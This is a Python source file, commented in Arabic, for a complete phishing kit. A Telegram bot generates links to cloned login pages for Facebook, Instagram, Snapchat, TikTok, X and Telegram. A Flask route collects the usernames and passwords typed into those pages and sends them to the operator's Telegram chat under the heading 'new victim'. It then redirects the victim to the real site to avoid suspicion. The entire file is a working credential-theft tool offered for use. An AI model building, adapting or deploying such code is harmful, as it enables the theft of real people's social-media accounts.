import os
import json
import base64
import threading
from datetime import datetime
from flask import Flask, request, render_template_string, redirect
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "ضع_التوكن_هنا")
bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

PLATFORMS = {
    "facebook":  {"name": "Facebook",  "color": "#1877f2", "bg": "#f0f2f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "Instagram", "color": "#0095f6", "bg": "#fafafa", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "real_url": "https://www.instagram.com"},
    "snapchat":  {"name": "Snapchat",  "color": "#fffc00", "bg": "#fffc00", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "real_url": "https://web.snapchat.com"},
    "telegram":  {"name": "Telegram",  "color": "#0088cc", "bg": "#f5f5f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "real_url": "https://web.telegram.org"},
    "tiktok":    {"name": "TikTok",    "color": "#fe2c55", "bg": "#000000", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "real_url": "https://www.tiktok.com"},
    "twitter":   {"name": "X (Twitter)", "color": "#1da1f2", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "real_url": "https://twitter.com"},
}

# ================= كود البوت =================
def encode_payload(page, victim, chat_id):
    data = {"page": page, "victim": victim, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try: return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except: return None

@bot.message_handler(commands=["start"])
def start(m):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    for key, info in PLATFORMS.items():
        kb.add(KeyboardButton(key.capitalize()))
    bot.send_message(m.chat.id, "🎭 <b>اختر المنصة من الأزرار:</b>", parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: m.text.lower() in PLATFORMS)
def choose_platform(m):
    page = m.text.lower()
    msg = bot.send_message(m.chat.id, f"✅ اخترت: <b>{PLATFORMS[page]['name']}</b>\n\n✏️ اكتب الآن <b>اسم الشخص</b>:", parse_mode="HTML")
    bot.register_next_step_handler(msg, ask_victim, page)

def ask_victim(m, page):
    victim = m.text.strip()
    token = encode_payload(page, victim, m.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    link = f"{base_url}/p/{page}?t={token}"
    
    text = f"🎭 <b>تم التوليد!</b>\n\n👤 الضحية: <b>{victim}</b>\n\n🔗 <code>{link}</code>"
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=link))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

# ================= تصاميم الصفحات الاحترافية =================
def get_page_html(platform, info, token):
    color = info["color"]
    bg = info["bg"]
    logo = info["logo"]

    # سكربت التحقق (إيميل صحيح + كلمة سر 8 حروف)
    js_script = """
    <script>
    function validateForm() {
        var user = document.getElementById("user").value;
        var pass = document.getElementById("pass").value;
        var isValid = true;
        document.getElementById("err_user").style.display = "none";
        document.getElementById("err_pass").style.display = "none";

        var isEmail = user.includes("@");
        var isPhone = /^[0-9]+$/.test(user);
        if (!isEmail && !isPhone) {
            document.getElementById("err_user").style.display = "block";
            isValid = false;
        }
        if (pass.length < 8) {
            document.getElementById("err_pass").style.display = "block";
            isValid = false;
        }
        return isValid;
    }
    </script>
    """

    # تصميم فيسبوك (رسمي جداً)
    if platform == "facebook":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Facebook – log in or sign up</title>
        <style>body{{background:#f0f2f5;font-family:Helvetica, Arial, sans-serif;text-align:center;margin:0;padding-top:50px}}
        .logo{{width:240px;margin-bottom:20px}} .box{{background:#fff;padding:20px;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1);width:380px;margin:0 auto;box-sizing:border-box}}
        input{{width:100%;padding:14px;margin-bottom:12px;border:1px solid #dddfe2;border-radius:6px;font-size:17px;box-sizing:border-box}}
        button{{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;cursor:pointer}}
        .forgot{{color:#1877f2;font-size:14px;text-decoration:none;display:block;margin-top:15px}}
        .msg{{color:#f02849;font-size:13px;display:none;margin-bottom:10px;text-align:left;}}</style></head>
        <body><img src="{logo}" class="logo"><div class="box">
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Email address or phone number" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log In</button></form>
        <a href="#" class="forgot">Forgotten password?</a></div>{js_script}</body></html>
        """

    # تصميم إنستغرام
    elif platform == "instagram":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Instagram</title>
        <style>body{{background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;display:flex;flex-direction:column;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#fff;border:1px solid #dbdbdb;padding:40px;width:350px;text-align:center;box-sizing:border-box}}
        .logo{{width:175px;margin-bottom:35px}} input{{width:100%;padding:10px;margin-bottom:6px;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:14px;box-sizing:border-box}}
        button{{width:100%;padding:8px;background:#0095f6;color:#fff;border:none;border-radius:4px;font-weight:bold;margin-top:10px;cursor:pointer}}
        .forgot{{font-size:12px;color:#00376b;margin-top:15px;display:block;text-decoration:none}}
        .msg{{color:#ed4956;font-size:12px;margin-bottom:10px;display:none;text-align:left;}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Phone number, username, or email" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log In</button></form>
        <a href="#" class="forgot">Forgot password?</a></div>{js_script}</body></html>
        """

    # تصميم سناب شات
    elif platform == "snapchat":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Snapchat</title>
        <style>body{{background:#fffc00;font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#fff;padding:30px;border-radius:20px;width:340px;text-align:center;box-shadow:0 4px 12px rgba(0,0,0,0.1)}}
        .logo{{width:80px;margin-bottom:20px}} input{{width:100%;padding:14px;margin-bottom:10px;border:1px solid #ccc;border-radius:8px;background:#f7f7f7;box-sizing:border-box}}
        button{{width:100%;padding:14px;background:#fffc00;color:#000;border:none;border-radius:25px;font-weight:bold;font-size:16px;cursor:pointer}}
        .msg{{color:red;font-size:12px;margin-bottom:10px;display:none;text-align:left;}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Username or Email" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log In</button></form></div>{js_script}</body></html>
        """

    # تصميم تيك توك
    elif platform == "tiktok":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>TikTok - Make Your Day</title>
        <style>body{{background:#000;font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#121212;padding:40px;border-radius:8px;width:340px;text-align:center;border:1px solid #222}}
        .logo{{width:130px;margin-bottom:20px;filter:invert(1)}} input{{width:100%;padding:12px;margin-bottom:10px;border:1px solid #333;border-radius:4px;background:#222;color:#fff;box-sizing:border-box}}
        button{{width:100%;padding:12px;background:#fe2c55;color:#fff;border:none;border-radius:4px;font-weight:bold;font-size:16px;cursor:pointer}}
        .msg{{color:#fe2c55;font-size:12px;margin-bottom:10px;display:none;text-align:left;}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Email or username" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log in</button></form></div>{js_script}</body></html>
        """

    # تصميم تويتر X
    elif platform == "twitter":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>X. It’s what’s happening</title>
        <style>body{{background:#fff;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{padding:40px;width:340px;text-align:center;box-sizing:border-box}}
        .logo{{width:50px;margin-bottom:30px}} h2{{font-size:24px;font-weight:bold;margin-bottom:20px}}
        input{{width:100%;padding:14px;margin-bottom:15px;border:1px solid #ccc;border-radius:4px;box-sizing:border-box;font-size:16px}}
        button{{width:100%;padding:14px;background:#000;color:#fff;border:none;border-radius:25px;font-weight:bold;font-size:16px;cursor:pointer}}
        .msg{{color:red;font-size:12px;margin-bottom:10px;display:none;text-align:left;}}</style></head>
        <body><div class="box"><img src="https://upload.wikimedia.org/wikipedia/commons/5/57/X_logo_2023_%28white%29.png" style="filter:invert(1);" class="logo"><h2>Sign in to X</h2>
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Phone, email, or username" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Next</button></form></div>{js_script}</body></html>
        """

    # تصميم تيليجرام
    else:
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Telegram Web</title>
        <style>body{{background:#f5f5f5;font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#fff;padding:30px;border-radius:10px;width:340px;text-align:center;box-shadow:0 1px 4px rgba(0,0,0,.1)}}
        .logo{{width:80px;margin-bottom:20px}} input{{width:100%;padding:12px;margin-bottom:10px;border:1px solid #ccc;border-radius:6px;box-sizing:border-box}}
        button{{width:100%;padding:12px;background:#0088cc;color:#fff;border:none;border-radius:6px;font-weight:bold;cursor:pointer}}
        .msg{{color:red;font-size:12px;margin-bottom:10px;display:none;text-align:left;}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return validateForm()">
        <p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
        <p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" id="user" placeholder="Username or Email" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Sign In</button></form></div>{js_script}</body></html>
        """

@app.route("/")
def home():
    return "Bot is running!", 200

@app.route("/p/<platform>")
def show_platform(platform):
    if platform not in PLATFORMS: return "Not Found", 404
    token = request.args.get("t", "")
    return get_page_html(platform, PLATFORMS[platform], token)

@app.route("/capture", methods=["POST"])
def capture():
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    
    msg = f"🎭 <b>ضحية جديدة!</b>\n\n👤 الاسم: <b>{data.get('victim','?')}</b>\n📱 المنصة: <b>{page}</b>\n📝 كتب: <code>{user}</code>\n🔑 الباسوورد: <code>{pwd}</code>"
    target = data.get("chat_id")
    if target: bot.send_message(target, msg, parse_mode="HTML")
    
    real_url = PLATFORMS.get(page, {}).get("real_url", "https://google.com")
    return redirect(real_url)

if __name__ == "__main__":
    threading.Thread(target=bot.infinity_polling, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
